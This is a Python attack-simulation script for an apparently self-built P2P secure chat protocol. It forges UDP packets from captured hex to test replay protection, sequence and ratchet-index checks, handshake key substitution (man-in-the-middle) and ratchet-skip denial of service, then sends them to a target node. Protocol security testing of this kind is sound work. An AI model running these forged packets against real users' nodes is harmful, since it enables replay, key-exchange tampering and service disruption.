import argparse
import os
import socket
import struct


def send_udp_raw(target_ip: str, target_port: int, data: bytes) -> None:
    family = socket.AF_INET6 if ":" in target_ip else socket.AF_INET
    with socket.socket(family, socket.SOCK_DGRAM) as sock:
        if family == socket.AF_INET6:
            sock.sendto(data, (target_ip, target_port, 0, 0))
        else:
            sock.sendto(data, (target_ip, target_port))


def build_attack_packet(raw_hex: str, mode: str) -> bytes:
    raw = bytearray(bytes.fromhex(raw_hex.strip()))
    if len(raw) < 44:
        raise ValueError("封包長度不足 44 Bytes 標準標頭")

    if mode == "replay":
        # 1. 原封不動重放側錄封包（測試傳輸層 ReceiveWindow 與握手 Nonce 防重放）
        return bytes(raw)

    elif mode == "header_tamper":
        # 1. 遞增 seq_num 繞過第一層傳輸視窗
        orig_seq = struct.unpack("!I", raw[18:22])[0]
        raw[18:22] = struct.pack("!I", orig_seq + 1)
        # 2. 將 chain_index 推進為下一預期值（例如原值 + 1，即 3 -> 4），使封包通過第二層棘輪索引檢查
        orig_chain = struct.unpack("!I", raw[48:52])[0]
        raw[48:52] = struct.pack("!I", orig_chain + 1)
        return bytes(raw)

    elif mode == "mitm_key":
        # 3. 針對 HS_STEP_2 封包，將對方的 32 Bytes X25519 臨時公鑰替換為隨機偽造公鑰
        if raw[1] != 0x03 or len(raw) < 109 or raw[44] != 0x02:
            raise ValueError("此模式需輸入 HS_STEP_2 (PacketType=0x03, Step=0x02) 的封包 Hex")
        raw[77:109] = os.urandom(32)
        return bytes(raw)

    elif mode == "ratchet_dos":
        # 4. 針對 DATA_MSG 封包，將 chain_index 竄改為 50000 測試跳躍上限防禦
        if raw[1] != 0x04 or len(raw) < 52:
            raise ValueError("此模式需輸入 DATA_MSG (PacketType=0x04) 的封包 Hex")
        raw[48:52] = struct.pack("!I", 50000)
        return bytes(raw)

    raise ValueError(f"不支援的攻擊模式: {mode}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="P2P Secure Chat 攻擊模擬工具")
    parser.add_argument("--ip", required=True, help="目標節點 IP（IPv4 或 IPv6）")
    parser.add_argument("--port", type=int, default=50000, help="目標節點 UDP 埠號")
    parser.add_argument(
        "--mode",
        required=True,
        choices=["replay", "header_tamper", "mitm_key", "ratchet_dos"],
        help="攻擊類型",
    )
    parser.add_argument("--hex", required=True, help="Wireshark 側錄的 UDP Payload Hex 字串")
    args = parser.parse_args()

    forged_packet = build_attack_packet(args.hex, args.mode)
    send_udp_raw(args.ip, args.port, forged_packet)
    print(f"[攻擊模擬] 已向 {args.ip}:{args.port} 發送 {args.mode} 測試封包 ({len(forged_packet)} Bytes)")